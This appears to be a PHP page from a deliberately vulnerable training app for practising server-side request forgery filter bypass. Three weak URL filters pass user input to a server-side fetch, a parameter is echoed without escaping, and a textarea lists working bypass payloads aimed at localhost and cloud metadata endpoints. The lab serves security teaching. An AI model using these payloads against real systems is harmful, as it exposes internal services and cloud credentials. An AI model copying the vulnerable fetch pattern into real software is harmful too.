<?php
// DVPS - SSRF Filter Bypass Lab
$vuln = $_GET['vuln'] ?? 'basic';
$url = $_GET['url'] ?? 'http://example.com';

$response = '';
$error = '';

// Security filters
function basic_ssrf_filter($url) {
    $blocked_hosts = ['localhost', '127.0.0.1', '169.254.169.254', '0.0.0.0'];
    $host = parse_url($url, PHP_URL_HOST);

    foreach ($blocked_hosts as $blocked) {
        if (stripos($host, $blocked) !== false) {
            return false;
        }
    }
    return $url;
}

function advanced_ssrf_filter($url) {
    $blocked_hosts = ['localhost', '127.0.0.1', '169.254.169.254', '0.0.0.0', '::1', 'internal'];
    $blocked_ips = ['127.', '10.', '192.168.', '172.16.', '169.254.'];

    $host = parse_url($url, PHP_URL_HOST);
    $ip = gethostbyname($host);

    // Check hostname
    foreach ($blocked_hosts as $blocked) {
        if (stripos($host, $blocked) !== false) {
            return false;
        }
    }

    // Check IP ranges
    foreach ($blocked_ips as $blocked_ip) {
        if (strpos($ip, $blocked_ip) === 0) {
            return false;
        }
    }

    return $url;
}

function waf_ssrf_filter($url) {
    // Comprehensive SSRF protection
    $parsed = parse_url($url);

    if (!$parsed || !isset($parsed['scheme']) || !in_array($parsed['scheme'], ['http', 'https'])) {
        return false;
    }

    $host = $parsed['host'];
    $ip = gethostbyname($host);

    // Block localhost variations
    $localhost_variants = [
        'localhost', '127.0.0.1', '0.0.0.0', '::1', '0000::1', '0177.0.0.1',
        '2130706433', '0x7f000001', '127.1', '127.0.1'
    ];

    if (in_array($host, $localhost_variants) || in_array($ip, $localhost_variants)) {
        return false;
    }

    // Block internal IPs
    $internal_ips = [
        '10.', '192.168.', '172.16.', '172.17.', '172.18.', '172.19.',
        '172.20.', '172.21.', '172.22.', '172.23.', '172.24.', '172.25.',
        '172.26.', '172.27.', '172.28.', '172.29.', '172.30.', '172.31.',
        '169.254.'
    ];

    foreach ($internal_ips as $internal) {
        if (strpos($ip, $internal) === 0) {
            return false;
        }
    }

    // DNS rebinding protection
    if ($host !== $ip && gethostbyname($host) === '127.0.0.1') {
        return false;
    }

    return $url;
}

if ($url) {
    $filtered_url = $url;

    switch($vuln) {
        case 'basic':
            $filtered_url = basic_ssrf_filter($url);
            if ($filtered_url === false) {
                $error = "❌ Blocked: Localhost access not allowed!";
            } else {
                $response = @file_get_contents($filtered_url);
                if ($response === false) {
                    $error = "Failed to fetch URL";
                }
            }
            break;

        case 'advanced':
            $filtered_url = advanced_ssrf_filter($url);
            if ($filtered_url === false) {
                $error = "❌ Blocked: Internal network access detected!";
            } else {
                $response = @file_get_contents($filtered_url);
                if ($response === false) {
                    $error = "Failed to fetch URL";
                }
            }
            break;

        case 'waf':
            $filtered_url = waf_ssrf_filter($url);
            if ($filtered_url === false) {
                $error = "❌ Blocked: WAF detected SSRF attempt!";
            } else {
                $response = @file_get_contents($filtered_url);
                if ($response === false) {
                    $error = "Failed to fetch URL";
                }
            }
            break;
    }
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>SSRF Filter Bypass Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>🛡️ SSRF Filter Bypass Lab</h1>
        <a href="../index.php">← Back to Protected Labs</a>

        <div class="vuln-type">
            <h3>Security Level: <?= ucfirst($vuln) ?> SSRF Protection</h3>

            <div class="bypass-list">
                <h4>SSRF Bypass Techniques:</h4>
                <ul>
                    <li><strong>IP Encoding:</strong> 127.0.0.1 → 2130706433, 0x7f000001, 0177.0.0.1</li>
                    <li><strong>Domain Redirection:</strong> spoofed.burpcollaborator.net</li>
                    <li><strong>URL Parser Confusion:</strong> http://google.com@127.0.0.1</li>
                    <li><strong>IPv6:</strong> http://[::]:80/, http://[::ffff:127.0.0.1]/</li>
                    <li><strong>Case Manipulation:</strong> http://LOCALHOST/</li>
                    <li><strong>Unicode:</strong> http://ⓛⓞⓒⓐⓛⓗⓞⓢⓣ/</li>
                    <li><strong>DNS Rebinding:</strong> Use TTL=0 DNS records</li>
                    <li><strong>Protocol Switching:</strong> file://, gopher://, dict://</li>
                </ul>
            </div>
        </div>

        <div>
            <a href="?vuln=basic">Basic Filter</a> |
            <a href="?vuln=advanced">Advanced Filter</a> |
            <a href="?vuln=waf">Enterprise WAF</a>
        </div>

        <form method="GET">
            <input type="hidden" name="vuln" value="<?= $vuln ?>">
            URL to fetch: <input type="text" name="url" value="<?= htmlspecialchars($url) ?>" style="width: 100%;">
            <button type="submit">Fetch URL</button>
        </form>

        <div class="vuln-type">
            <strong>Filtered URL:</strong> <?= htmlspecialchars($filtered_url ?? 'BLOCKED') ?>
        </div>

        <?php if ($error): ?>
            <div class="error"><?= $error ?></div>
        <?php endif; ?>

        <?php if ($response): ?>
            <div class="result">
                <strong>Response (first 1000 chars):</strong><br>
                <pre><?= htmlspecialchars(substr($response, 0, 1000)) ?></pre>
            </div>
        <?php endif; ?>

        <div class="vuln-type">
            <h4>Working Bypass Payloads:</h4>
            <textarea style="width: 100%; height: 200px; font-family: monospace;">
# Basic Filter Bypass:
http://127.0.0.1:8080
http://localhost/admin
http://169.254.169.254/latest/meta-data/

# Advanced Filter Bypass:
http://0177.0.0.1/          # Octal
http://2130706433/          # Decimal
http://0x7f000001/          # Hexadecimal
http://127.1/               # Shortened
http://[::ffff:127.0.0.1]/  # IPv6

# URL Parser Bypass:
http://google.com@127.0.0.1
http://127.0.0.1#@google.com
http://127.0.0.1:80+&@google.com:80/

# DNS Bypass:
http://spoofed.burpcollaborator.net
http://localhost.attacker.com
http://127.0.0.1.nip.io

# Case/Encoding Bypass:
http://LOCALHOST
http://127.0.0.1%00@google.com
http://%36%31%36%32%36%35%36%33%36%34%36%39%36%35%36%34%2e%36%33%36%66%36%64

# Cloud Metadata Bypass:
http://169.254.169.254/
http://metadata.google.internal/
http://169.254.169.254/latest/user-data
            </textarea>
        </div>
    </div>
</body>
</html>
